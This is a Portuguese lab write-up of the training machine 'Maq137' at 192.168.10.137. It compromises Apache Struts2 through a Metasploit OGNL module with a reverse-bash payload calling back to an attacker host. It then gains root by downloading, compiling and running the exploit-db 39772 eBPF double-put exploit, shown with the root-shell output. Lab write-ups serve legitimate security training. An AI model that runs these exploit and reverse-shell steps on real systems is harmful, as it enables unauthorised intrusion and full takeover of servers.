# Maq137 - Servidor Web Jakarta — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** WEB Hacking Nível Fácil
- **Alvo:** `192.168.10.137`
- **Data:** 10/02/2026 *(última edição no Notion)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.137
```

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
Service Info: OS: Linux
```

A enumeração de diretórios identificou `/manager/` e `/host-manager/`. Enquanto testava credenciais padrão no Tomcat Manager, naveguei pela aplicação e encontrei uma funcionalidade de upload em `/struts2-showcase/fileupload/upload.action`.

## 2. Exploração (Apache Struts2 — OGNL)

Explorei a vulnerabilidade no **Apache Struts2** via Metasploit:

```text
use exploit/multi/http/struts2_content_type_ognl
set RHOSTS 192.168.10.137
set RPORT 8080
set TARGETURI /struts2-showcase/fileupload/upload.action
set PAYLOAD cmd/unix/reverse_bash
set LHOST 192.168.100.2
set LPORT 4455
run
```

Estabilizei a shell com:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## 3. Escalação de Privilégios

Verifiquei o kernel e a distribuição:

```text
Linux maq137 4.4.0-21-generic #37-Ubuntu SMP x86_64 GNU/Linux
Ubuntu 16.04 LTS
```

### Tentativas que não funcionaram
- **Dirty COW:** embora o kernel fosse vulnerável, a *race condition* causou **Kernel Panic** e derrubou a máquina antes de concluir a escalação.
- **AF_PACKET:** por depender de uma corrida probabilística entre *threads*, tornou-se lento e inviável no ambiente.

### Solução final: eBPF Double Put (`39772.zip`)

O kernel `4.4.0-21` do Ubuntu `16.04` permite que usuários comuns carreguem programas **eBPF** por padrão e falha ao validar o descritor de arquivo do mapa eBPF, causando um decremento duplo (`double fdput()`) e levando a uma condição controlada de *Use-After-Free (UAF)*.

```bash
wget https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/39772.zip
unzip 39772.zip
cd 39772
tar -xvf exploit.tar
cd ebpf_mapfd_doubleput_exploit
chmod +x compile.sh
./compile.sh
./doubleput
```

```text
starting writev
woohoo, got pointer reuse
suid file detected, launching rootshell...
we have root privs now...
root@maq137:/root# whoami
root
```

## 4. Captura da Flag

Acessei `/root/flag.txt` e capturei a flag:

- **Flag:** `<FLAG_REDACTED>`
